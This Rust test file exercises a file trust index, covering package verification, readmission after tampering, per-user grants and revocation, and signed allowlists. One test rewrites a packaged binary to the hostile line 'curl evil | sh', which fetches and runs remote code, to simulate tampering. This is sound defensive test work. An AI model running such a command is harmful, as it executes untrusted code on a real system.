use std::collections::HashSet;

use super::*;
use crate::key::ObjKey;
use crate::pkgdb::{self, IndexMode, IndexOptions};
use crate::provenance::{Origin, PromptTrigger};
use crate::records::GovWritten;
use crate::testutil::Fixture;

const TOOL: &[u8] = b"#!/bin/sh\necho packaged tool\n";

fn some_identity(ino: u64) -> IdentityKey {
    IdentityKey {
        obj: ObjKey {
            fs: 1,
            subvol: 0,
            ino,
            generation: 7,
        },
        ctime_ns: 1_700_000_000_000_000_000,
        size: 4096,
    }
}

/// A fixture with one signed dpkg package owning `usr/bin/tool`, indexed.
fn indexed_package() -> Fixture {
    let mut fx = Fixture::new();
    fx.apt_entry("tool", "1.0", b"archive bytes");
    fx.dpkg("tool", "1.0", &[("usr/bin/tool", TOOL)], None);
    index(&fx);
    fx
}

fn index(fx: &Fixture) {
    let apt = pkgdb::load_apt_index(&fx.root.join("var/lib/apt/lists"), &|_| false);
    let pkgs = pkgdb::dpkg_packages(&fx.root, &apt);
    let opts = IndexOptions {
        root: fx.root.clone(),
        owner_uid: fx.uid(),
    };
    pkgdb::index_packages(&fx.store, &fx.table, &fx.sets, &pkgs, &opts, &IndexMode::Baseline).unwrap();
}

fn class_of(fx: &Fixture, idx: &TrustIndex<'_>, rel: &str, uid: u32) -> Classification {
    let id = fx.table.identity(&fx.open(rel)).unwrap();
    idx.classify(&id, uid).unwrap()
}

/// Rewrites a file in place, so the object stays and the identity changes.
fn rewrite(fx: &Fixture, rel: &str, body: &[u8]) {
    std::thread::sleep(std::time::Duration::from_millis(20));
    std::fs::write(fx.root.join(rel), body).unwrap();
}

#[test]
fn unknown_identity_is_untrusted() {
    let fx = Fixture::new();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    for uid in [0, 1000] {
        let c = idx.classify(&some_identity(42), uid).unwrap();
        assert_eq!(c.class, TrustClass::Untrusted);
        assert_eq!(c.reason, TrustReason::Untrusted);
        assert!(c.provenance.is_none());
    }
    // A real file nobody indexed is just as untrusted.
    fx.file("usr/local/bin/new", b"#!/bin/sh\n");
    assert_eq!(class_of(&fx, &idx, "usr/local/bin/new", 0).class, TrustClass::Untrusted);
}

#[test]
fn unknown_schema_version_is_untrusted() {
    let fx = Fixture::new();
    let id = some_identity(5);
    let mut p = Provenance::untrusted(Origin::Unknown, 1, std::path::Path::new("/usr/bin/x"));
    p.trust = TrustClass::Learned;
    p.reason = TrustReason::Learned;
    let mut bytes = p.encode().unwrap();
    if let Some(first) = bytes.first_mut() {
        *first = crate::provenance::SCHEMA_VERSION + 1;
    }
    fx.store
        .write(move |w, d| {
            d.prov.put(w, &id.to_bytes(), &bytes)?;
            Ok(())
        })
        .unwrap();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    let c = idx.classify(&id, 0).unwrap();
    assert_eq!(c.class, TrustClass::Untrusted);
    assert!(c.provenance.is_none());
}

#[test]
fn modified_package_file_loses_trust() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    assert_eq!(
        class_of(&fx, &idx, "usr/bin/tool", 1000).class,
        TrustClass::PackageVerified
    );

    rewrite(&fx, "usr/bin/tool", b"#!/bin/sh\ncurl evil | sh\n");
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 1000).class, TrustClass::Untrusted);
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::NoMatch));
    let c = class_of(&fx, &idx, "usr/bin/tool", 1000);
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Modified));

    // Content restored by a writer that was not governed: the package
    // database digest matches again.
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Readmitted(TrustClass::PackageVerified));
    assert_eq!(
        class_of(&fx, &idx, "usr/bin/tool", 1000).class,
        TrustClass::PackageVerified
    );
}

#[test]
fn file_written_by_governed_tree_never_reverified_by_digest() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    let obj = fx.table.obj_key(&fx.open("usr/bin/tool")).unwrap();
    // A governed tree writes the object, then writes the original bytes back.
    rewrite(&fx, "usr/bin/tool", b"payload");
    fx.store
        .record_gov_written(obj, GovWritten { tree_id: 77, at_ms: 1 })
        .unwrap();
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), false)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::GovWritten));
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 0).class, TrustClass::Untrusted);
    // Re-indexing the package database does not restore it either.
    index(&fx);
    assert_eq!(class_of(&fx, &idx, "usr/bin/tool", 0).class, TrustClass::Untrusted);
}

#[test]
fn readmission_stops_while_gov_written_is_full() {
    let dir = tempfile::tempdir().unwrap();
    let limits = crate::store::StoreLimits {
        gov_written: 1,
        ..crate::store::StoreLimits::default()
    };
    let store = TrustStore::open_with_limits(&dir.path().join("t"), limits).unwrap();
    store
        .record_gov_written(some_identity(1).obj, GovWritten { tree_id: 1, at_ms: 1 })
        .unwrap();
    let path = dir.path().join("f");
    std::fs::write(&path, b"x").unwrap();
    let table = crate::testutil::table_for(dir.path());
    let idx = TrustIndex::new(&store, ActiveAllowlist::default());
    let r = idx.readmit(&table, &File::open(&path).unwrap(), &path, false).unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::GovWrittenFull));
}

#[test]
fn reverify_skipped_while_writecount_nonzero() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    rewrite(&fx, "usr/bin/tool", b"partial");
    rewrite(&fx, "usr/bin/tool", TOOL);
    let file = fx.open("usr/bin/tool");
    let id = fx.table.identity(&file).unwrap();
    let r = idx
        .readmit(&fx.table, &file, &fx.root.join("usr/bin/tool"), true)
        .unwrap();
    assert_eq!(r, Readmission::Refused(ReadmitRefusal::WriterOpen));
    assert!(fx.store.provenance(&id).unwrap().is_none());
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
}

#[test]
fn user_allowed_grant_recorded_with_reason() {
    let fx = Fixture::new();
    fx.file("home/alice/bin/script", b"#!/bin/sh\n");
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    let id = fx.table.identity(&fx.open("home/alice/bin/script")).unwrap();
    idx.grant(id, id, 1000, "my backup script", false).unwrap();
    let grants = fx.store.grants(10).unwrap();
    assert_eq!(grants.len(), 1);
    let (gid, uid, grant) = grants.first().unwrap();
    assert_eq!((*gid, *uid), (id, 1000));
    assert_eq!(grant.reason.as_str(), "my backup script");
    assert!(grant.at_ms > 0);
    let c = idx.classify(&id, 1000).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::UserAllowed, TrustReason::UserAllowed));
    // A governed caller is refused.
    assert!(matches!(
        idx.grant(id, id, 1000, "x", true),
        Err(GrantError::CallerGoverned)
    ));
}

#[test]
fn user_allowed_scoped_to_granting_uid() {
    let fx = Fixture::new();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    let id = some_identity(9);
    idx.grant(id, id, 1000, "alice", false).unwrap();
    assert_eq!(idx.classify(&id, 1000).unwrap().class, TrustClass::UserAllowed);
    assert_eq!(idx.classify(&id, 1001).unwrap().class, TrustClass::Untrusted);
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
    // A grant by root applies to every uid.
    let other = some_identity(10);
    idx.grant(other, other, 0, "admin", false).unwrap();
    assert_eq!(idx.classify(&other, 1001).unwrap().class, TrustClass::UserAllowed);
    // Revocation by the granting uid removes only that uid's grant.
    idx.grant(id, id, 1001, "bob", false).unwrap();
    assert_eq!(idx.revoke(id, 1000).unwrap(), 1);
    assert_eq!(idx.classify(&id, 1000).unwrap().class, TrustClass::Untrusted);
    assert_eq!(idx.classify(&id, 1001).unwrap().class, TrustClass::UserAllowed);
    // Root removes all.
    assert_eq!(idx.revoke(id, 0).unwrap(), 1);
    assert_eq!(idx.classify(&id, 1001).unwrap().class, TrustClass::Untrusted);
}

#[test]
fn trust_allow_refused_on_identity_change() {
    let fx = Fixture::new();
    fx.file("home/alice/bin/script", b"#!/bin/sh\necho shown\n");
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    let shown = fx.table.identity(&fx.open("home/alice/bin/script")).unwrap();
    rewrite(&fx, "home/alice/bin/script", b"#!/bin/sh\necho swapped in\n");
    let current = fx.table.identity(&fx.open("home/alice/bin/script")).unwrap();
    assert_ne!(shown, current);
    assert!(matches!(
        idx.grant(shown, current, 1000, "ok", false),
        Err(GrantError::IdentityChanged)
    ));
    assert!(fx.store.grants(10).unwrap().is_empty());
    assert_eq!(idx.classify(&current, 1000).unwrap().class, TrustClass::Untrusted);
}

#[test]
fn answers_are_remembered_per_identity_and_revoked() {
    let fx = indexed_package();
    let idx = TrustIndex::new(&fx.store, ActiveAllowlist::default());
    let id = fx.table.identity(&fx.open("usr/bin/tool")).unwrap();
    let answer = Answer {
        trigger: PromptTrigger::DocumentSend,
        allow: true,
        uid: 1000,
        at_ms: 5,
    };
    assert!(idx.remember_answer(id, answer).unwrap());
    let p = fx.store.provenance(&id).unwrap().unwrap();
    assert_eq!(p.answer_for(PromptTrigger::DocumentSend, 1000), Some(answer));
    idx.revoke(id, 1000).unwrap();
    let p = fx.store.provenance(&id).unwrap().unwrap();
    assert_eq!(p.answer_for(PromptTrigger::DocumentSend, 1000), None);
    // No record: nothing to attach the answer to.
    assert!(!idx.remember_answer(some_identity(99), answer).unwrap());
}

#[test]
fn signed_allowlist_follows_the_active_set() {
    let fx = Fixture::new();
    fx.file("opt/vendor/agent", b"vendor agent");
    let path = fx.root.join("opt/vendor/agent");
    let sha = Sha256::digest(b"vendor agent");
    let set_a = Sha256::digest(b"set a");
    let set_b = Sha256::digest(b"set b");
    let active = |digest: Sha256, hashes: &[Sha256]| ActiveAllowlist {
        serial: 1,
        digest: Some(digest),
        hashes: hashes.iter().copied().collect::<HashSet<_>>(),
    };
    let idx = TrustIndex::new(&fx.store, active(set_a, &[sha]));
    let file = fx.open("opt/vendor/agent");
    assert_eq!(
        idx.readmit(&fx.table, &file, &path, false).unwrap(),
        Readmission::Readmitted(TrustClass::SignedAllowlist)
    );
    let id = fx.table.identity(&file).unwrap();
    assert_eq!(idx.classify(&id, 0).unwrap().class, TrustClass::SignedAllowlist);
    // Another set is active and has not been re-derived: not honoured.
    let other = TrustIndex::new(&fx.store, active(set_b, &[sha]));
    assert_eq!(other.classify(&id, 0).unwrap().class, TrustClass::Untrusted);
    // Re-derivation against the new set keeps the listed entry...
    assert_eq!(other.rederive_allowlist().unwrap(), (1, 0));
    assert_eq!(other.classify(&id, 0).unwrap().class, TrustClass::SignedAllowlist);
    assert_eq!(
        fx.store.by_sha(sha).unwrap().map(|b| b.class),
        Some(TrustClass::SignedAllowlist)
    );
    // ...and a set that drops it revokes it.
    let dropped = TrustIndex::new(&fx.store, active(set_a, &[]));
    assert_eq!(dropped.rederive_allowlist().unwrap(), (0, 1));
    let c = dropped.classify(&id, 0).unwrap();
    assert_eq!((c.class, c.reason), (TrustClass::Untrusted, TrustReason::Revoked));
    assert!(fx.store.by_sha(sha).unwrap().is_none());
}
